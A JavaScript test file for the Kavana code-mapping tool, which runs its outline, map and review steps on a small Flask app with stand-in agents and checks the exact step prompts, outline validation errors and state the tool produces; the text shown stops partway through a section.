// Kavana for existing code (../../12-plan-reverse.md): kavana next, steps 1 to 7 (10.6 and 10.7), kavana verify --sheets,
// the tests of the project in "leave" (R15), the rules R18 to R39 (R28 is in test7.mjs), and both roads of the update run (10.10).
// Made-up agents write the files that the real ones would write. The tool is KAVANA_TOOL, or else the one of the plugin
// (node build-cli.mjs <folder> builds it). The last line is `N FAILURE(S)` or `ALL PASSED`, and the exit
// code is 1 when a check failed.
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import crypto from 'node:crypto';
import vm from 'node:vm';
import { spawnSync } from 'node:child_process';
import { fileURLToPath } from 'node:url';

const dir = path.dirname(fileURLToPath(import.meta.url));
const SHIPPED = fs.realpathSync(path.resolve(process.env.KAVANA_TOOL || path.join(dir, '..', '..', 'claude-plugin', 'tool', 'kavana.mjs')));
let TOOL = SHIPPED;   // the tool that the helpers run: every section starts with the shipped one

// ------------------------------------------------------------------------------------------------ the helpers
let failures = 0, passes = 0, skipped = 0;
function ok(cond, msg) { if (!cond) { failures++; console.log('  FAIL: ' + msg); } else { passes++; console.log('  ok: ' + msg); } }
function section(t) { use(SHIPPED); console.log('\n=== ' + t); }
function crashed(e) { failures++; console.log('  FAIL: a check crashed: ' + (e && e.stack ? e.stack.split('\n').slice(0, 4).join(' | ') : e)); }
const S = (...lines) => lines.join('\n');
const J = (s) => JSON.stringify(s);
// a text against the text that it must be, with the first place where they differ
function same(label, got, want) {
  if (got === want) return ok(true, label);
  let i = 0; while (i < got.length && i < want.length && got[i] === want[i]) i++;
  const line = (t) => t.slice(0, i).split('\n').length;
  ok(false, label + '\n      first difference at line ' + line(got) + ': GOT ' + J(got.slice(Math.max(0, i - 40), i + 100)) + '\n                              WANTED ' + J(want.slice(Math.max(0, i - 40), i + 100)));
}

const TMP = fs.mkdtempSync(path.join(fs.realpathSync(os.tmpdir()), 'kavana-test8-'));
process.on('exit', () => fs.rmSync(TMP, { recursive: true, force: true }));
let folders = 0;
function put(root, files) {
  for (const [name, text] of Object.entries(files)) { const f = path.join(root, name); fs.mkdirSync(path.dirname(f), { recursive: true }); fs.writeFileSync(f, text, 'utf8'); }
}
function folder(files) { const root = path.join(TMP, 'p' + (++folders)); fs.mkdirSync(root); put(root, files); return root; }
const read = (root, name) => fs.readFileSync(path.join(root, name), 'utf8');
const there = (root, name) => fs.existsSync(path.join(root, name));
const state = (root) => JSON.parse(read(root, '.kavana/reverse.json'));
function toolEnv(root, args, env) {
  const r = spawnSync(process.execPath, [TOOL, ...args, '--dir', root, '--date', '2026-12-22'], { encoding: 'utf8', timeout: 120000,
    env: { ...process.env, KAVANA_HOME: path.join(TMP, 'home'), CLAUDE_CODE_EFFORT_LEVEL: '', CLAUDE_CODE_SUBAGENT_MODEL: '', ...env } });
  return { code: r.status, out: r.stdout || '', err: r.stderr || '' };
}
const tool = (root, ...args) => toolEnv(root, args, {});
// every first mapping starts with a plan: the planner, made up, and AREAS PLANNED. The next call of next is the first step
const A_PLAN = { about: 'The shed of tools.', how: ['Each route becomes a function, and each page a page.'] };
function plan(root, run = tool) {
  const r = run(root, 'next'), request = /^request: (.*)$/m.exec(r.out);
  if (!/^STEP: PLAN /.test(r.out) || !request) throw new Error('no step of the plan: ' + r.out + r.err);
  fs.writeFileSync(/^answer:     (.*)$/m.exec(fs.readFileSync(request[1], 'utf8'))[1], JSON.stringify(A_PLAN));
  const p = run(root, 'next');
  if (!/^AREAS PLANNED: /.test(p.out)) throw new Error('not planned: ' + p.out + p.err);
  return r;
}
// every file and folder under root with the hash of its bytes; leave: the names at the top that are left out
function snapshot(root, leave = []) {
  const got = [];
  (function walk(at) {
    for (const e of fs.readdirSync(path.join(root, at), { withFileTypes: true })) {
      const name = at ? at + '/' + e.name : e.name, full = path.join(root, name);
      if (leave.includes(name)) continue;
      if (e.isDirectory()) { got.push(name + '/'); walk(name); }
      else got.push(name + ' ' + (e.isSymbolicLink() ? 'link to ' + fs.readlinkSync(full) : crypto.createHash('sha1').update(fs.readFileSync(full)).digest('hex')));
    }
  })('');
  return got.sort().join('\n');
}
const KAVANA_OWN = ['kavana', '.kavana', '.claude', 'kavana.json', '.gitignore'];
const slash = (p) => p.replace(/\\/g, '/');
let PLUGIN = slash(path.join(path.dirname(TOOL), '..'));
function use(tool) { TOOL = tool; PLUGIN = slash(path.join(path.dirname(tool), '..')); }
const NEXT = (root, more = '') => 'node "' + slash(TOOL) + '" next' + more + ' --dir "' + slash(root) + '"';
// a STOP of agents that did not get through: once without asking, on Opus, before the user is told
const ONCE = 'Run this once now, without asking the user: the agents of that try run on Opus.';
// a place changed on both sides: a step that keeps both, with the two ways
const BOTH = 'STEP: THE SAME PLACE CHANGED IN THE KAVANA FILES AND IN THE CODE. Nothing was written.';
const KEEP_BOTH = (root) => ['Keep both, without asking:', '1. Copy the Kavana files named above into .kavana/by-hand/.', '2. Run the line below: these parts follow the code, and everything else goes on.', NEXT(root, ' --code'),
  '3. After DONE, put the user\'s words from the copy back into the Kavana files and run the line below: they are built into the code as it is then. Where the words and the new code contradict each other, leave the code\'s version and tell the user both at the end.', NEXT(root),
  'Where the user already said which side is right, run the --code line when the code is right, and this one when the Kavana files are right:', NEXT(root, ' --source')];

// ------------------------------------------------------------------------------------------------ the app: three routes
const APP = {
  'app/main.py': S('from flask import Flask, redirect, render_template, request', '', 'from db import get_db', '', 'app = Flask(__name__)', '', '',
    '@app.route("/")', 'def index():', '    tools = get_db().execute("SELECT * FROM tool ORDER BY name").fetchall()', '    return render_template("index.html", tools=tools)', '', '',
    '@app.route("/add", methods=["POST"])', 'def add():', '    name = request.form["name"]', '    if not name:', '        return "Name is required.", 400',
    '    db = get_db()', '    db.execute("INSERT INTO tool (name) VALUES (?)", (name,))', '    db.commit()', '    return redirect("/")', '', '',
    '@app.route("/<int:id>/remove", methods=["POST"])', 'def remove(id):', '    db = get_db()', '    db.execute("DELETE FROM tool WHERE id = ?", (id,))', '    db.commit()', '    return redirect("/")', ''),
  'app/templates/index.html': S('<!doctype html>', '<title>Tools</title>', '<link rel="stylesheet" href="/static/style.css">', '<h1>Tools</h1>',
    '<form action="/add" method="post">', '  <input name="name">', '  <button>Add</button>', '</form>',
    '<ul>', '  {% for tool in tools %}', '    <li>{{ tool["name"] }}', '      <form action="/{{ tool[\'id\'] }}/remove" method="post"><button>Remove</button></form>', '    </li>', '  {% endfor %}', '</ul>', ''),
  'app/schema.sql': S('DROP TABLE IF EXISTS tool;', '', 'CREATE TABLE tool (', '  id INTEGER PRIMARY KEY AUTOINCREMENT,', '  name TEXT NOT NULL', ');', ''),
  'app/static/style.css': S('body { font-family: sans-serif; }', 'h1 { color: #333; }', ''),
  '.env': 'SECRET_KEY=a-secret-from-the-env-5521\n',
  'tests/test_app.py': S('def test_add(db):', "    db.execute(\"insert into tool (name) values ('x')\")", '')
};

// ------------------------------------------------------------------------------------------------ the made-up agents
// the outliner: every declaration, "to map" for every description, and the slices
const SITE = S('@html @python @css', 'website ToolShed {', '    page ToolsPage at "/" {', '        webpart("to map")', '        webpart("to map")', '    }', '}',
  'function addTool(name: text) {', '    "to map"', '    "to map"', '}', 'function removeTool(id: number) {', '    "to map"', '}', '');
const STORE = S('@sqlite', 'database ShedData {', '    table Tools "The tools of the shed." {', '        name: text "The name of the tool."', '    }', '}', '');
const OUTLINE = { slices: [{ name: 'pages', kav: ['kavana/site.kav'], code: ['app/main.py', 'app/templates/index.html'] }, { name: 'store', kav: ['kavana/store.kav'], code: ['app/schema.sql', 'app/static/style.css'] }] };
const outliner = (root, outline = OUTLINE, kav = { 'kavana/site.kav': SITE, 'kavana/store.kav': STORE }) =>
  put(root, { ...kav, '.kavana/reverse/outline.json': typeof outline === 'string' ? outline : JSON.stringify(outline) });
// the mappers: the descriptions, and the places
const SITE_DONE = S('@html @python @css', 'website ToolShed {', '    page ToolsPage at "/" {', '        webpart("every tool by its name, in the order of the names, each with a button that removes it")', '        webpart("a form that adds a tool by its name")', '    }', '}',
  'function addTool(name: text) {', '    "refuse an empty name with the message Name is required"', '    "save the tool, then show the list again"', '}', 'function removeTool(id: number) {', '    "remove the tool with this id, then show the list again"', '}', '');
const PAGES_ANSWER = {
  clauses: {
    'page:ToolsPage/webpart:1': ['app/main.py:8-11', 'app/templates/index.html:9-15'], 'page:ToolsPage/webpart:2': ['app/templates/index.html:5-8'],
    'function:addTool/line:1': ['app/main.py:14-18'], 'function:addTool/line:2': ['app/main.py:19-22'], 'function:removeTool/line:1': ['app/main.py:25-30']
  },
  left: [{ at: 'app/main.py:1-5', why: 'setup', says: 'Imports and the app.' }, { at: 'app/templates/index.html:1-4', why: 'plumbing', says: 'The head of the page.' }],
  gaps: []
};
const STORE_ANSWER = {
  clauses: { 'database:ShedData/engine': ['app/schema.sql:1'], 'table:Tools/column:name': ['app/schema.sql:3-6'] },
  left: [{ at: 'app/static/style.css', why: 'style', says: 'The look of the page.' }],
  gaps: [{ at: 'table:Tools', says: 'The id of a tool is made by the database.' }]
};
const changed = (answer, change) => { const a = JSON.parse(JSON.stringify(answer)); change(a); return a; };
const mapper = (root, slice, answer, kav = {}) => put(root, { ...kav, ['.kavana/reverse/map/' + slice + '.json']: typeof answer === 'string' ? answer : JSON.stringify(answer) });
const pages = (root, answer = PAGES_ANSWER, site = SITE_DONE) => mapper(root, 'pages', answer, { 'kavana/site.kav': site });
const store = (root, answer = STORE_ANSWER, kav) => mapper(root, 'store', answer, kav);

// a new project at the outline step, and at the map step
function atOutline(more = {}) { const root = folder({ ...APP, ...more }); tool(root, 'init', '--existing'); plan(root); tool(root, 'next'); return root; }
function atMap(more) { const root = atOutline(more); outliner(root); tool(root, 'next'); return root; }
// what the outline request and a map request say was wrong
const problems = (root) => { const t = read(root, '.kavana/reverse/outline-request.md'), i = t.indexOf('\nYOUR LAST OUTLINE HAD PROBLEMS\n'); return i < 0 ? [] : t.slice(i + 32).trimEnd().split('\n'); };
const sent = (root, slice) => { const t = read(root, '.kavana/reverse/map/' + slice + '-request.md'), i = t.indexOf('\nSENT BACK\n'); return i < 0 ? [] : t.slice(i + 11).trimEnd().split('\n'); };
const AGAIN = (slice) => 'Your last answer is ' + slice + '.last.json. Give the whole answer again, with these put right:';
// the fingerprint of the source, as a review request names it
const projectOf = (request) => /"source": "([0-9a-f]+)"/.exec(request)[1];
const agents = (out) => [...out.matchAll(/^kavana-mapper {3}(?:model: [a-z]+ {3})?request: .*\/map\/([a-z0-9-]+)-request\.md$/gm)].map((m) => m[1]);
const first = (out) => out.split('\n')[0];
// a review of the source that passes, so that kavana record goes on
function reviewed(root) {
  const request = tool(root, 'review', 'request', '--all').out;
  put(root, { 'review-answer.txt': J({ source: /"source": "([0-9a-f]+)"/.exec(request)[1], verdict: 'ready', summary: 's', descriptions: [...request.matchAll(/^ {2}(d\d+) /gm)].map((m) => ({ id: m[1], intent: 'Say what the code does.', agent: [] })), findings: [], units: {} }) });
  return tool(root, 'review', 'apply', path.join(root, 'review-answer.txt'));
}
// the entries of one list of kavana places or verify
function listed(out, label) {
  const lines = out.split('\n'), at = lines.indexOf(label + ':'), got = [];
  for (let i = at + 1; at >= 0 && i < lines.length && lines[i].startsWith('  '); i++) got.push(lines[i].slice(2));
  return got;
}
const placesFor = (root, answer) => { put(root, { 'mapper-answer.txt': J(answer) }); return tool(root, 'places', path.join(root, 'mapper-answer.txt')); };
const EXISTING = J({ kavana: '0.1', source: 'kavana', code: 'existing', output: '.' });

const REVIEW_STEP = (root) => S('STEP: REVIEW   (the descriptions of the existing code)',
  'Start the agent kavana-reviewer. Give it exactly these two lines and nothing else:', '', 'request: ' + slash(root) + '/.kavana/review-request.md', 'answer: ' + slash(root) + '/.kavana/review-answer.json', '',
  'It writes its answer into that file and replies with the word done. If it replies with a JSON object instead, save that object, word for word, into the answer file. Do not read the request or the answer yourself. Then run:', NEXT(root), '');
const CHECK_STEP = (root, done, all, slices, up = []) => S('STEP: CHECK   (' + done + ' of ' + all + ' parts are checked)',
  'Start these agents at the same time, each with exactly its one line:', '', ...slices.map((s) => 'kavana-map-checker   ' + (up.includes(s) ? 'model: opus   ' : '') + 'sheet: ' + slash(root) + '/.kavana/reverse/check/' + s + '.md'), '',
  ...(up.length ? ['Where a line names a model, start that agent with this model.'] : []),
  'Each reads its sheet, writes its answer, and replies with the word done. Do not read them yourself. Then run:', NEXT(root), '');
// both answers passed the check of the tool: the review is the next step
const MAPPED = REVIEW_STEP;

// the reviewer: an intent line for every description that the request asks for. change: makes the answer something else
function reviewAnswer(root, change = (a) => a) {
  const request = read(root, '.kavana/review-request.md'), about = /"about": "(\w+)"/.exec(request);
  const answer = { source: /"source": "([0-9a-f]+)"/.exec(request)[1], ...(about ? { about: about[1] } : {}), verdict: 'ready', summary: 'A list of tools.',
    descriptions: [...request.matchAll(/^ {2}([de]\d+) /gm)].map((m) => ({ id: m[1], intent: 'Say what the code does.' })), findings: [] };
  put(root, { '.kavana/review-answer.json': JSON.stringify(change(answer)) });
}
// the check agents
const sheetNames = (out) => [...out.matchAll(/^kavana-map-checker {3}sheet: .*\/check\/([a-z0-9-]+)\.md$/gm)].map((m) => m[1]);
const checked = (root, answers) => put(root, Object.fromEntries(Object.entries(answers).map(([slice, text]) => ['.kavana/reverse/check/' + slice + '.txt', text])));
const sheet = (root, slice) => read(root, '.kavana/reverse/check/' + slice + '.md');
// a project whose maps passed: the review is the next step
function atReview(more) { const root = atMap(more); pages(root); store(root); tool(root, 'next'); return root; }
// from the review to the sheets, and on to the end: every sheet passes
function atCheck(root) { reviewAnswer(root); return tool(root, 'next'); }
function toDone(root) {
  let r = atCheck(root);
  for (let i = 0; i < 9 && sheetNames(r.out).length; i++) { checked(root, Object.fromEntries(sheetNames(r.out).map((s) => [s, 'passed\n']))); r = tool(root, 'next'); }
  return r;
}
const SERVE = (root) => 'node "' + PLUGIN + '/tool/serve-ide.mjs" "' + slash(root) + '/.kavana/ide"';
const PAGES_LINES = (root) => ['THE PAGES. Run this, and give the user the links it prints, the one after the review first:', SERVE(root) + ' --detach',
  'They also open from the disk: ' + slash(root) + '/.kavana/ide/after-review.html and ' + slash(root) + '/.kavana/ide/before-review.html. They hold the whole Kavana source: think before sharing them.'];
const OUTLINE_STEP =(root, files, lines) => S('STEP: OUTLINE   (' + files + ' files, ' + lines + ' lines of code)',
  'Start the agent kavana-outliner. Give it exactly this line and nothing else:', '', 'request: ' + slash(root) + '/.kavana/reverse/outline-request.md', '',
  'It writes the Kavana files and its answer, and replies with the word done. Do not read them yourself. Then run:', NEXT(root), '');
// a slice that comes back a second time, by the tool or by the check, names a model one up: MAPPER and MODELS_SAY
const MAPPER = (root, s, up) => 'kavana-mapper   ' + (up ? 'model: opus   ' : '') + 'request: ' + slash(root) + '/.kavana/reverse/map/' + s + '-request.md';
const MODELS_SAY = 'Where a line names a model, start that agent with this model.';
const MAP_STEP = (root, done, all, slices, up = []) => S('STEP: MAP   (' + done + ' of ' + all + ' parts are mapped)',
  'Start these agents at the same time, each with exactly its one line:', '', ...slices.map((s) => MAPPER(root, s, up.includes(s))), '', ...(up.length ? [MODELS_SAY] : []),
  'Each writes its Kavana files and its answer, and replies with the word done. Do not read them yourself. Then run:', NEXT(root), '');

// the update run (10.10)
const REVIEW_BUILD = (root) => REVIEW_STEP(root).replace('(the descriptions of the existing code)', '(the descriptions that changed, before they are built)');
const BUILD_STEP = (root, n, again = false, up = false) => S('STEP: BUILD   (' + n + ' changed description' + (n === 1 ? '' : 's') + ', one builder)',
  ...(again ? [] : ['FOR THE USER: Commit your work first: the builder changes files of this project.']),
  'Start the agent kavana-builder-existing' + (up ? ', with model: opus' : '') + '. Give it exactly this line and nothing else:', '', 'work: ' + slash(root) + '/.kavana/reverse/build.md', '',
  'It changes the code, writes its report and replies with the word done. Change no file of the project while it works, and do not read the report yourself. Then run:', NEXT(root), '');
const FOLLOWING = 'STEP: MAP   (the Kavana files follow the code that changed)';
const UPDATE_STEP = (root, up = false) => S(FOLLOWING, 'Start these agents at the same time, each with exactly its one line:', '', MAPPER(root, 'update', up), '', ...(up ? [MODELS_SAY] : []),
  'Each writes its Kavana files and its answer, and replies with the word done. Do not read them yourself. Then run:', NEXT(root), '');
const requestOf = (root) => read(root, '.kavana/reverse/map/update-request.md');
// what stands in the request of an update in place of the two lists of a first mapping
const listsOf = (root) => { const t = requestOf(root), i = t.indexOf('\nTHE CODE CHANGED.'); return t.slice(i + 1, t.indexOf('\nANSWER\n')).replace(/\n\n… stands for .*\n?/, '').trimEnd().split('\n'); };
const UPDATE_HEAD = 'THE CODE CHANGED. The Kavana files have to follow it. Touch nothing else.';
const UPDATE_TAIL = 'Your answer holds only the clauses that you described anew or whose place moved, each with all its places. Take out a description whose code is gone. Where the text is still true, leave it and answer only its places.';
const LISTS = (...lines) => J([UPDATE_HEAD, ...lines, UPDATE_TAIL]);
function edit(root, name, from, to) {
  const was = read(root, name);
  if (!was.includes(from)) throw new Error('not in ' + name + ': ' + from);
  put(root, { [name]: was.replace(from, to) });
}
// the mapper of an update: its edits of the Kavana files, and its answer
function follow(root, clauses, edits = [], left = [], also) { for (const [name, from, to] of edits) edit(root, name, from, to); mapper(root, 'update', { clauses, left, gaps: [], ...(also ? { also } : {}) }); }
// a review when the step asks for one, and every sheet passes, to the end
function finishUpdate(root) {
  let r = onward(root);
  for (let i = 0; i < 5 && sheetNames(r.out).length; i++) { checked(root, { update: 'passed\n' }); r = onward(root); }
  return r;
}
const mapOf = (root) => JSON.parse(read(root, 'kavana/kavana-map.json'));
const verified = (root) => tool(root, 'verify').out.endsWith('\nthe mapping is complete\n');
// R43, R48: what a mapper is told of a description that it moved past another one, when their code did not change places
const MOVED_PAST = (first, second) => first + ': it now stands before ' + second + ', which it stood after, and their code did not change places that way: put it back, or give the reason in `also`';

// ================================================================================================ the whole way
section('init --existing, the outline, the maps, and the check of the tool');
try {
  const root = folder(APP), code = () => snapshot(root, KAVANA_OWN);
  const before = code();
  const init = tool(root, 'init', '--existing');
  ok(init.code === 0 && init.out.includes('\n              The tests of the project are in "leave" (change the list as you like):\n                tests/\n') && J(JSON.parse(read(root, 'kavana.json')).leave) === J(['tests/']),
    'init --existing puts the tests into "leave", and says so ' + J(init.err));

  const planStep = plan(root);
  ok(planStep.out.startsWith('STEP: PLAN   (4 files, 44 lines of code)\n') && read(root, 'kavana/plan.md').includes('\nThe shed of tools.\n'), 'every first mapping starts with a plan ' + J(planStep.out));
  const one = tool(root, 'next');
  same('the first step: the outline', J([one.code, one.out, one.err]), J([0, OUTLINE_STEP(root, 4, 44), '']));
  const inventory = S('FILES', 'Ways in and out are found by their common forms. There may be others: look for them as you read.',
    'app/main.py   22 lines   route: 8, 14, 25 · table write: 20, 28', 'app/schema.sql   5 lines   table write: 1, 3', 'app/static/style.css   2 lines', 'app/templates/index.html   15 lines   form: 5, 12', '',
    'NOT READ, MAY HOLD SECRETS', '.env', '', 'LEFT OUT BY kavana.json', 'tests/');
  same('.kavana/reverse/inventory.md', read(root, '.kavana/reverse/inventory.md'), inventory + '\n');
  same('the request of the outliner', read(root, '.kavana/reverse/outline-request.md'), S(
    'You are writing the outline of a Kavana project that describes existing code.',
    'project:    ' + slash(root), 'write to:   ' + slash(root) + '/kavana/', 'answer:     ' + slash(root) + '/.kavana/reverse/outline.json',
    'language:   ' + slash(root) + '/.kavana/reverse/language.md', 'webparts:   ' + slash(root) + '/.kavana/reverse/stdlib-web.md      (only Form and DataTable may be used)',
    'plan:       ' + slash(root) + '/kavana/plan.md      (read it first and follow it; where the code shows that it is wrong, the code is right)', '',
    'The code is the source of truth. Change no file of it.', 'Kavana files that are there already: none', '', inventory, '',
    'ANSWER', '{ "slices": [ { "name": "tools", "kav": ["kavana/tools.kav"], "code": ["app/tools.py", "app/base.css:1-80"] } ] }',
    'Every Kavana file is in exactly one slice. Every line of every file under FILES is in at least one slice.', 'A slice has at most 1,500 lines, style sheets not counted.',
    'A slice may carry "level": "simple" (markup, styles, plain lists and forms) or "hard" (money, permissions, long rules with many branches): a cheaper or a stronger model maps it. Give the other slices none.', ''));
  // R50: what a step waits with: the marks of kavana.json and .kavana/, and a seal over the state
  const plain = (s) => { delete s.watch; delete s.watchSkip; delete s.seal; return s; };
  same('the state', J(plain(state(root))), J({ form: 1, code: state(root).code, outline: { fails: 0, done: false }, slices: [], maps: {}, checked: {}, open: [], reviewFails: 0, done: false, waiting: ['outline'], misses: {} }));
  ok(Object.keys(state(root).watch).includes('kavana.json') && !Object.keys(state(root).watch).some((f) => f === '.kavana/reverse.json') && state(root).watchSkip['.kavana/reverse/outline.json'], 'the files an agent may not change are marked, its answer is not ' + J(state(root).watchSkip));
  same('the fingerprints of the code in the state: the files in scope', J(Object.keys(state(root).code).sort()), J(['app/main.py', 'app/schema.sql', 'app/static/style.css', 'app/templates/index.html']));
  const again = tool(root, 'next');
  same('a repeated call prints the same step', J([again.code, again.out]), J([0, one.out]));

  outliner(root);
  const two = tool(root, 'next');
  same('the outline is taken, and the two slices are mapped at the same time', J([two.code, two.out, two.err]), J([0, MAP_STEP(root, 0, 2, ['pages', 'store']), '']));
  ok(there(root, '.kavana/reverse/outline.last.json') && !there(root, '.kavana/reverse/outline.json'), 'the answer of the outliner is kept as outline.last.json');
  same('the request of a mapper', read(root, '.kavana/reverse/map/pages-request.md'), S(
    'You are mapping one part of existing code to Kavana.',
    'project:      ' + slash(root), 'your files:   kavana/site.kav        (you may edit these and no other file)', 'your code:    app/main.py, app/templates/index.html',
    'answer:       ' + slash(root) + '/.kavana/reverse/map/pages.json', 'language:     ' + slash(root) + '/.kavana/reverse/language.md', '',
    'PLACES THAT NEED CODE',
    'page:ToolsPage/webpart:1    (kavana/site.kav, line 4)', 'page:ToolsPage/webpart:2    (kavana/site.kav, line 5)', 'function:addTool/line:1    (kavana/site.kav, line 9)',
    'function:addTool/line:2    (kavana/site.kav, line 10)', 'function:removeTool/line:1    (kavana/site.kav, line 13)', '',
    'WAYS IN AND OUT IN YOUR CODE',
    'app/main.py:8 [route] @app.route("/")', 'app/main.py:14 [route] @app.route("/add", methods=["POST"])', 'app/main.py:20 [table write] db.execute("INSERT INTO tool (name) VALUES (?)", (name,))',
    'app/main.py:25 [route] @app.route("/<int:id>/remove", methods=["POST"])', 'app/main.py:28 [table write] db.execute("DELETE FROM tool WHERE id = ?", (id,))',
    'app/templates/index.html:5 [form] <form action="/add" method="post">', 'app/templates/index.html:12 [form] <form action="/{{ tool[\'id\'] }}/remove" method="post"><button>Remove</button></form>', '',
    'ANSWER', '{ "clauses": { "<address>": ["file:from-to"] },', '  "left":     [ { "at": "file:from-to", "why": "setup|plumbing|style|dead", "says": "…" } ],', '  "gaps":     [ { "at": "<address>", "says": "…" } ] }', ''));
  ok(read(root, '.kavana/reverse/map/store-request.md').includes('\nPLACES THAT NEED CODE\ndatabase:ShedData/engine    (kavana/store.kav, line 1)\ntable:Tools/column:name    (kavana/store.kav, line 4)\n\n'),
    'the request of the other mapper asks for the places of its own Kavana file ' + J(read(root, '.kavana/reverse/map/store-request.md')));
  const repeat = tool(root, 'next');
  same('a repeated call prints the same step', J([repeat.code, repeat.out]), J([0, two.out]));

  pages(root);
  const half = tool(root, 'next');
  same('one answer of two: the other mapper alone', J([half.code, half.out]), J([0, MAP_STEP(root, 1, 2, ['store'])]));
  store(root);
  const last = tool(root, 'next');
  same('both answers pass the check of the tool', J([last.code, last.out, last.err]), J([0, REVIEW_STEP(root), '']));
  ok(there(root, '.kavana/places.json') && there(root, '.kavana/reverse/map/pages.last.json') && !there(root, '.kavana/reverse/map/pages.json') && state(root).maps.store.done === true && state(root).done === false,
    'places.json is written, the answers are kept as .last.json, and the run is not done');
  const v = tool(root, 'verify');
  ok(v.code === 0 && v.out.endsWith('\nthe mapping is complete\n'), 'kavana verify passes on it ' + J(v.out + v.err));
  same('and a repeated call prints the same', tool(root, 'next').out, REVIEW_STEP(root));
  same('every file of the app is as it was, byte for byte', code(), before);
} catch (e) { crashed(e); }

// ================================================================================================ the checks of the outline
section('the check of the outline: each rule fails once');
try {
  const root = atOutline();
  const two = (change) => { const o = JSON.parse(JSON.stringify(OUTLINE)); change(o.slices); return o; };
  const fails = (label, outline, want, kav) => {
    outliner(root, outline, kav);
    const r = tool(root, 'next', '--retry');
    same(label, J([r.code, first(r.out), problems(root), state(root).outline.fails]), J([0, 'STEP: OUTLINE   (4 files, 44 lines of code)', want, 1]));
  };
  fails('no JSON', 'all is well', ['the answer holds no JSON object']);
  outliner(root, '{ "slices": [ } ]');
  tool(root, 'next', '--retry');
  ok(problems(root).length === 1 && problems(root)[0].startsWith('the answer is not valid JSON: '), 'broken JSON ' + J(problems(root)));
  fails('"slices" that is no list', '{ "slices": {} }', ['"slices" is an object, and it is a list']);
  fails('a slice with no name', two((s) => { delete s[0].name; }), ['"name" of slice 1 is missing, and it is a text']);
  fails('"code" that is no list of texts', two((s) => { s[1].code = [1]; }), ['item 1 of "code" of slice 2 is a number, and it is a text']);
  fails('a name that is no name of a slice', two((s) => { s[0].name = 'Pages!'; }), ['the name of a slice is 1 to 40 of a-z, 0-9 and -, and "Pages!" is not']);
  fails('two slices of one name', two((s) => { s[1].name = 'pages'; }), ['two slices are named pages']);
  fails('a Kavana file in no slice', two((s) => { s[1].kav = []; }), ['kavana/store.kav is in no slice']);
  fails('a Kavana file in two slices', two((s) => { s[1].kav.push('./kavana/site.kav'); }), ['kavana/site.kav is in 2 slices: pages, store']);
  fails('a Kavana file that is not there', two((s) => { s[0].kav.push('kavana/nope.kav'); }), ['slice pages: there is no Kavana file kavana/nope.kav']);
  fails('code that is no range', two((s) => { s[1].code.push('app/main.py:x'); }), ['slice store: not a place: app/main.py:x. Write file:from-to']);
  fails('a file that is not in scope', two((s) => { s[1].code.push('.env', 'tests/test_app.py'); }), ['slice store: .env is not a file under FILES', 'slice store: tests/test_app.py is not a file under FILES']);
  fails('a range past the end of a file', two((s) => { s[1].code.push('app/schema.sql:1-99'); }), ['slice store: app/schema.sql has 6 lines, and the slice asks for 1-99']);
  fails('a range that starts past the end', two((s) => { s[1].code.push('app/schema.sql:7'); }), ['slice store: app/schema.sql has 6 lines, and the slice asks for 7-7']);
  fails('lines in no slice', two((s) => { s[0].code = ['app/main.py:1-22', 'app/templates/index.html']; }), ['in no slice: app/main.py:23-30']);
  outliner(root, OUTLINE, { 'kavana/site.kav': SITE.replace('function addTool', '@effort(1) @effort(2)\nfunction addTool'), 'kavana/store.kav': STORE });
  tool(root, 'next', '--retry');
  ok(problems(root).length === 1 && /^kavana\/site\.kav:\d+:\d+  error K031  /.test(problems(root)[0]), 'an error of stage 1 ' + J(problems(root)));
  fails('no website', OUTLINE, ['there is no website or app: one of the Kavana files declares  website <Name> { … }'], { 'kavana/site.kav': SITE.slice(SITE.indexOf('function addTool')), 'kavana/store.kav': STORE });

  // 2,000 lines are taken, and 2,001 are refused; style sheets are not counted
  const big = atOutline({ 'app/big.py': 'x = 1\n'.repeat(1958), 'app/big.css': 'a {}\n'.repeat(500) });
  const slices = { slices: [{ name: 'all', kav: ['kavana/site.kav', 'kavana/store.kav'], code: ['app/main.py', 'app/templates/index.html', 'app/schema.sql', 'app/static/style.css', 'app/big.py:1-941', 'app/big.py:900-1958', 'app/big.css'] }] };
  outliner(big, slices);
  const taken = tool(big, 'next');
  ok(first(taken.out) === 'STEP: MAP   (0 of 1 parts are mapped)', 'a slice of 2,000 lines is taken, its style sheets not counted ' + J(taken.out + taken.err));
  const over = atOutline({ 'app/big.py': 'x = 1\n'.repeat(1959) });
  outliner(over, { slices: [{ name: 'all', kav: ['kavana/site.kav', 'kavana/store.kav'], code: ['app/main.py', 'app/templates/index.html', 'app/schema.sql', 'app/static/style.css', 'app/big.py'] }] });
  tool(over, 'next');
  same('and one of 2,001 lines is refused', J(problems(over)), J(['slice all has 2001 lines, style sheets not counted, and a slice has at most 1,500']));

  // Kavana files that are there already are named, and the outliner keeps them
  const kept = folder({ ...APP, 'kavana/store.kav': STORE, 'kavana.json': J({ kavana: '0.1', source: 'kavana', code: 'existing', output: '.' }) });
  plan(kept);
  tool(kept, 'next');
  ok(read(kept, '.kavana/reverse/outline-request.md').includes('\nKavana files that are there already: kavana/store.kav\n'), 'a Kavana file that is there is named in the request');
  ok(there(kept, '.gitignore') && read(kept, '.gitignore').includes('/.kavana/*'), 'and a project with no .gitignore gets its block before the working files');
} catch (e) { crashed(e); }

section('a range one line past the end is taken: a reader of a file shows an empty line after the last');
try {
  const near = atOutline();
  outliner(near, changed(OUTLINE, (a) => { a.slices[1].code = ['app/schema.sql:1-7', 'app/static/style.css']; }));
  const o = tool(near, 'next');
  same('a slice with app/schema.sql:1-7 of 6 lines is kept as 1-6', J([first(o.out), state(near).slices[1].code]), J(['STEP: MAP   (0 of 2 parts are mapped)', ['app/schema.sql:1-6', 'app/static/style.css']]));
  store(near);
  pages(near, changed(PAGES_ANSWER, (a) => { a.clauses['function:removeTool/line:1'] = ['app/main.py:25-31']; }));
  same('an answer with app/main.py:25-31 of 30 lines passes', tool(near, 'next').out, MAPPED(near));
} catch (e) { crashed(e); }

section('the outline, three times: the run stops until --retry');
try {
  const root = atOutline();
  const bad = () => { outliner(root, { slices: [] }); return tool(root, 'next'); };
  const want = ['kavana/site.kav is in no slice', 'kavana/store.kav is in no slice', 'in no slice: app/main.py:1-30', 'in no slice: app/schema.sql:1-6', 'in no slice: app/static/style.css:1-2', 'in no slice: app/templates/index.html:1-15'];
  ok(first(bad().out).startsWith('STEP: OUTLINE') && first(bad().out).startsWith('STEP: OUTLINE'), 'a bad outline goes back twice');
  same('with its problems', J(problems(root)), J(want));
  const third = bad();
